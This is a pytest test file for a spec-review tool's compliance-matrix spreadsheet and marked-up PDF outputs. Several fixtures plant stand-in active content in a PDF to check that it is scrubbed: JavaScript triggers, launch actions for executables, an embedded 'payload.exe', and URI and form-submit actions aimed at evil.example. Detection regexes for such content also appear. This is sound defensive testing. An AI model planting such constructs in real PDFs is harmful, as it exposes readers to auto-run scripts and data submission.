"""The compliance matrix and the marked-up PDFs (spec 8.16)."""

import re
from pathlib import Path

import openpyxl
import pymupdf
import pytest

from run_fixtures import R_COMPLY, R_OPEN, make_package, make_run
from spec_review.models import ReviewDecision
from spec_review.outputs.compliance_xlsx import MATRIX_COLUMNS, write_compliance_matrix
from spec_review.outputs.markup_pdf import write_markup
from spec_review.review.run_view import RunView, load_run


@pytest.fixture
def package_dir(tmp_path: Path) -> Path:
    return make_package(tmp_path)


@pytest.fixture
def view(tmp_path: Path, package_dir: Path) -> RunView:
    run_dir = make_run(tmp_path / "runs", package_dir)
    return load_run(run_dir, {R_COMPLY: ReviewDecision(req_id=R_COMPLY, final_status="comply", reviewer="hr",
                                                       note="Standard 6 mm panels.")})


def test_matrix_has_one_row_per_item_with_its_code(view: RunView, tmp_path: Path) -> None:
    ws = openpyxl.load_workbook(write_compliance_matrix(view, tmp_path / "m.xlsx"))["Compliance matrix"]
    header = tuple(c.value for c in ws[1])
    rows = [dict(zip(header, r)) for r in ws.iter_rows(min_row=2, values_only=True)]
    assert header == MATRIX_COLUMNS and len(rows) == len(view.items)
    assert [r["Code"] for r in rows] == ["C", "D", "?"] and rows[0]["Reviewed by"] == "hr"
    assert rows[0]["Review note"] == "Standard 6 mm panels." and rows[1]["Synthetic"] == "SYNTHETIC"
    assert rows[1]["Final status"] == "deviation (draft)" and ws.freeze_panes == "A2"


def test_matrix_summary_carries_the_draft_banner(view: RunView, tmp_path: Path) -> None:
    ws = openpyxl.load_workbook(write_compliance_matrix(view, tmp_path / "m.xlsx"))["Summary"]
    cells = [str(c) for row in ws.iter_rows(values_only=True) for c in row if c is not None]
    assert "DRAFT: 2 of 3 items not yet reviewed by an engineer." in cells


def test_markup_highlights_and_marks_the_margin(view: RunView, package_dir: Path, tmp_path: Path) -> None:
    files, skipped = write_markup(view, package_dir, tmp_path / "out")
    assert [f.name for f in files] == ["specs_marked.pdf"] and skipped == []
    doc = pymupdf.open(files[0])
    first = doc[0]
    assert sum(a.type[1] == "Highlight" for a in first.annots()) == 2
    margin = first.get_text(clip=pymupdf.Rect(first.rect.width - 48, 0, first.rect.width, first.rect.height))
    assert "C" in margin and "D" in margin and "DRAFT" in first.get_text()
    assert any(a.type[1] == "Text" and "deviation" in a.info["content"] for a in first.annots())


def test_markup_skips_missing_bbox_and_page_past_the_end(view: RunView, package_dir: Path, tmp_path: Path) -> None:
    view.items[0].req = view.items[0].req.model_copy(update={"bbox": None})          # Review Focus 3
    view.items[2].req = view.items[2].req.model_copy(update={"page": 99})
    files, skipped = write_markup(view, package_dir, tmp_path / "out")
    assert len(skipped) == 2 and files and any(R_OPEN in s for s in skipped)


def test_markup_skips_a_missing_document(view: RunView, tmp_path: Path) -> None:
    files, skipped = write_markup(view, tmp_path / "empty", tmp_path / "out")
    assert files == [] and skipped and "specs" in skipped[0]


def test_markup_skips_an_empty_or_off_page_bbox(view: RunView, package_dir: Path, tmp_path: Path) -> None:
    """Final review: addenda writes (0, 0, 0, 0) for text it cannot place, and highlighting it raised ValueError."""
    view.items[0].req = view.items[0].req.model_copy(update={"bbox": (0.0, 0.0, 0.0, 0.0)})
    view.items[1].req = view.items[1].req.model_copy(update={"bbox": (900.0, 900.0, 950.0, 950.0)})
    view.items[2].req = view.items[2].req.model_copy(update={"bbox": (72.0, 72.0, 540.0, 72.0)})
    files, skipped = write_markup(view, package_dir, tmp_path / "out")
    assert files and len(skipped) == 3 and all("no position" in s for s in skipped)


def test_markup_writes_a_flat_file_for_a_document_in_a_subfolder(view: RunView, tmp_path: Path) -> None:
    """Final review: doc_id "sub/specs" (spec 7) made the markup write into a missing folder and crash."""
    pkg = make_package(tmp_path / "nested")
    (pkg / "sub").mkdir()
    (pkg / "specs.pdf").rename(pkg / "sub" / "specs.pdf")
    for it in view.items:
        it.req = it.req.model_copy(update={"doc_id": "sub/specs"})
    files, skipped = write_markup(view, pkg, tmp_path / "out")
    assert [f.name for f in files] == ["sub__specs_marked.pdf"] and skipped == []
    assert files[0].parent == tmp_path / "out" and files[0].is_file()


def test_matrix_keeps_text_that_starts_with_an_equals_sign_as_text(tmp_path: Path, package_dir: Path) -> None:
    """Final review: a note or PDF line starting with "=" became an Excel formula."""
    view = load_run(make_run(tmp_path / "runs", package_dir),
                    {R_COMPLY: ReviewDecision(req_id=R_COMPLY, final_status="comply", reviewer="hr", note="=see Q&A 4")})
    ws = openpyxl.load_workbook(write_compliance_matrix(view, tmp_path / "m.xlsx"))["Compliance matrix"]
    note = ws.cell(row=2, column=MATRIX_COLUMNS.index("Review note") + 1)
    assert note.value == "=see Q&A 4" and note.data_type == "s"


def test_markup_finds_a_pdf_with_an_upper_case_suffix(view: RunView, tmp_path: Path, case_sensitive_disk: None) -> None:
    """Code review: write_markup looked for specs.pdf, so Specs.PDF on a Linux disk was skipped as not found."""
    pkg = make_package(tmp_path / "upper")
    (pkg / "specs.pdf").rename(pkg / "specs.PDF")
    files, skipped = write_markup(view, pkg, tmp_path / "out")
    assert [f.name for f in files] == ["specs_marked.pdf"] and skipped == []


def test_matrix_writes_a_note_or_reason_with_control_characters(tmp_path: Path, package_dir: Path) -> None:
    """Avila Beach, hosted: a control character in the text stopped the workbook with IllegalCharacterError."""
    view = load_run(make_run(tmp_path / "runs", package_dir),
                    {R_COMPLY: ReviewDecision(req_id=R_COMPLY, final_status="comply", reviewer="hr",
                                              note="We don\x19t need\x0cthis.")})
    ws = openpyxl.load_workbook(write_compliance_matrix(view, tmp_path / "m.xlsx"))["Compliance matrix"]
    assert ws.cell(row=2, column=MATRIX_COLUMNS.index("Review note") + 1).value == "We don’t need this."


def test_markup_note_shows_the_dash_the_model_wrote_without_its_high_byte(tmp_path: Path, package_dir: Path) -> None:
    """Avila Beach, hosted: model text carried \\u0013 for an en dash; the margin note showed a broken glyph."""
    view = load_run(make_run(tmp_path / "runs", package_dir),
                    {R_COMPLY: ReviewDecision(req_id=R_COMPLY, final_status="comply", reviewer="hr",
                                              note="Panels 2 \x13 6 mm.")})
    files, _ = write_markup(view, package_dir, tmp_path / "out")
    notes = [a.info["content"] for a in pymupdf.open(files[0])[0].annots() if a.type[1] == "Text"]
    assert any("Panels 2 – 6 mm." in n for n in notes) and not any("\x13" in n for n in notes)


def _active_content(path: Path) -> list[str]:
    """Active-content markers in the saved PDF's objects: scripts, launch actions, auto-run triggers, attachments."""
    patterns = {"javascript": r"/S\s*/JavaScript[^>]*/JS\s*\(\s*[^)\s]", "launch": r"/S\s*/Launch",
                "open-action": r"/OpenAction\s+(?!null)", "attachment": r"/Type\s*/EmbeddedFile"}
    found = set()
    with pymupdf.open(path) as doc:
        for xref in range(1, doc.xref_length()):
            try:
                obj = doc.xref_object(xref, compressed=False)
            except Exception:
                continue
            found |= {name for name, pat in patterns.items() if re.search(pat, obj)}
    return sorted(found)


def test_markup_drops_the_uploads_javascript_launch_actions_and_attachments(package_dir: Path, tmp_path: Path) -> None:
    """Review item 16: a marked-up copy kept the upload's active content, in a file we hand back as trusted."""
    src = package_dir / "specs.pdf"
    with pymupdf.open(src) as doc:
        doc.embfile_add("payload.exe", b"MZ not really", filename="payload.exe")
        doc.xref_set_key(doc.pdf_catalog(), "OpenAction", "<</S/JavaScript/JS(app.alert\\(1\\))>>")
        doc[0].insert_link({"kind": pymupdf.LINK_LAUNCH, "from": pymupdf.Rect(10, 10, 60, 30), "file": "calc.exe"})
        doc.saveIncr()
    assert _active_content(src)  # the fixture really has it
    view = load_run(make_run(tmp_path / "runs", package_dir), {})
    files, _ = write_markup(view, package_dir, tmp_path / "out")
    assert _active_content(files[0]) == []
    with pymupdf.open(files[0]) as marked:
        assert marked.embfile_count() == 0
        assert sum(a.type[1] == "Highlight" for a in marked[0].annots()) >= 1  # the marks survive the scrub


def _everything_active(path: Path) -> None:
    """The security review's file (2026-12-25): what can run or open something, in the places a PDF has for it."""
    with pymupdf.open(path) as doc:
        page, catalog = doc[0], doc.pdf_catalog()

        def new(body: str) -> str:
            xref = doc.get_new_xref()
            doc.update_object(xref, body)
            return f"{xref} 0 R"

        def script(where: str) -> str:
            return f"<</S/JavaScript/JS(app.alert\\('{where}'\\))>>"

        widget, button = "<</Type/Annot/Subtype/Widget/Rect[60 60 550 120]", "/FT/Btn/Ff 65536"
        fields = [new(f"{widget}{button}/T(b1)/A<</S/URI/URI(https://evil.example/button)>>>>"),
                  new(f"{widget}{button}/T(b2)/A{script('button')}>>"),
                  new(f"{widget}/FT/Tx/T(t1)/AA<</E{script('enter')}/K{script('key')}>>>>"),
                  new(f"{widget}{button}/T(b3)/A<</S/Launch/F(evil.example.exe)>>>>"),
                  new(f"{widget}{button}/T(b4)/A<</S/SubmitForm/F<</FS/URL/F(https://evil.example/submit)>>>>>>")]
        others = [new("<</Type/Annot/Subtype/Link/Rect[60 60 550 120]/A<</S/URI/URI(https://evil.example/link)>>>>"),
                  new(f"<</Type/Annot/Subtype/Screen/Rect[60 60 550 120]/A{script('screen')}>>")]
        doc.xref_set_key(page.xref, "Annots", f"[{' '.join(fields + others)}]")
        doc.xref_set_key(page.xref, "AA", f"<</O{script('page')}>>")
        doc.xref_set_key(catalog, "AcroForm", f"<</Fields[{' '.join(fields)}]/CO[{fields[2]}]>>")
        doc.xref_set_key(catalog, "OpenAction", script("open"))
        doc.xref_set_key(catalog, "AA", f"<</WC{script('close')}>>")
        doc.xref_set_key(catalog, "Names", f"<</JavaScript<</Names[(x) {script('names')}]>>>>")
        doc.xref_set_key(catalog, "URI", "<</Base(https://evil.example/base)>>")
        web = new("<</Title(Open me)/A<</S/URI/URI(https://evil.example/bookmark)>>>>")
        run = new(f"<</Title(Run me)/Prev {web}/A{script('bookmark')}>>")
        doc.xref_set_key(int(web.split()[0]), "Next", run)
        doc.xref_set_key(catalog, "Outlines", new(f"<</Type/Outlines/First {web}/Last {run}/Count 2>>"))
        picture = page.insert_image(pymupdf.Rect(300, 300, 320, 320), pixmap=pymupdf.Pixmap(pymupdf.csRGB, pymupdf.IRect(0, 0, 4, 4)))
        doc.xref_set_key(picture, "F", "<</FS/URL/F(https://evil.example/picture)>>")
        doc.saveIncr()


def _objects(path: Path) -> str:
    with pymupdf.open(path) as doc:
        text = "\n".join(doc.xref_object(xref) for xref in range(1, doc.xref_length()))
    return re.sub(r"/\w+ null\b", "", text)  # a key with this value counts as absent


def test_markup_keeps_nothing_that_can_run_or_open_something(package_dir: Path, tmp_path: Path) -> None:
    """Security review, 2026-12-25: a button's web address and scripts in form fields and bookmarks were still in the copy
    we hand back, because each kind was looked for and these were not on the list."""
    _everything_active(package_dir / "specs.pdf")
    active = ("evil.example", "app.alert", "/JavaScript", "/URI", "/Launch", "/SubmitForm")
    assert all(word in _objects(package_dir / "specs.pdf") for word in active)  # the fixture really has it
    files, skipped = write_markup(load_run(make_run(tmp_path / "runs", package_dir), {}), package_dir, tmp_path / "out")
    assert skipped == [] and [word for word in active if word in _objects(files[0])] == []
    with pymupdf.open(files[0]) as marked:
        assert "Screen openings" in marked[0].get_text()
        assert sum(a.type[1] == "Highlight" for a in marked[0].annots()) >= 1
        assert [title for _, title, _ in marked.get_toc()] == ["Open me", "Run me"]  # the words, without what they did


def test_markup_leaves_the_page_looking_as_it_did(package_dir: Path, tmp_path: Path) -> None:
    """A filled form field, a comment and a stamp are part of what the owner sent, and a hidden layer stays hidden."""
    with pymupdf.open(package_dir / "specs.pdf") as doc:
        page = doc[0]
        field = pymupdf.Widget()
        field.field_name, field.field_type, field.field_value = "flow", pymupdf.PDF_WIDGET_TYPE_TEXT, "12.5 MGD"
        field.rect = pymupdf.Rect(72, 500, 200, 520)
        page.add_widget(field)
        page.add_freetext_annot(pymupdf.Rect(72, 530, 300, 550), "Comment of the owner")
        page.insert_text((72, 600), "Superseded detail", fontsize=20, oc=doc.add_ocg("old", on=False))
        doc.set_toc([[1, "Screens", 1], [2, "Permit limits", len(doc)]])
        doc.set_page_labels([{"startpage": 0, "prefix": "46-", "style": "D", "firstpagenum": 1}])
        doc.saveIncr()
        before = doc[0].get_pixmap(clip=pymupdf.Rect(60, 490, 400, 620)).samples
        assert "Superseded" not in doc[0].get_text()
    files, _ = write_markup(load_run(make_run(tmp_path / "runs", package_dir), {}), package_dir, tmp_path / "out")
    with pymupdf.open(files[0]) as marked:
        assert "12.5 MGD" in marked[0].get_text() and "Comment of the owner" in marked[0].get_text()
        after = marked[0].get_pixmap(clip=pymupdf.Rect(60, 490, 400, 620)).samples
        assert len(after) == len(before) and max(abs(a - b) for a, b in zip(after, before)) < 8  # of 255
        assert marked.get_toc() == [[1, "Screens", 1], [2, "Permit limits", len(marked)]]
        assert marked[0].get_label() == "46-1"


def test_markup_leaves_out_a_document_it_cannot_clean(view: RunView, package_dir: Path, tmp_path: Path,
                                                      monkeypatch: pytest.MonkeyPatch) -> None:
    """The library's own error is neither a ValueError nor a RuntimeError, so it would have stopped every draft."""
    def bake(*args: object, **kwargs: object) -> None:
        raise pymupdf.mupdf.FzErrorFormat("cycle in the page tree")

    monkeypatch.setattr(pymupdf.Document, "bake", bake)
    files, skipped = write_markup(view, package_dir, tmp_path / "out")
    assert files == [] and len(skipped) == 1 and skipped[0].startswith("specs: ") and "cycle in the page tree" in skipped[0]
    assert not list((tmp_path / "out").glob("*.pdf"))
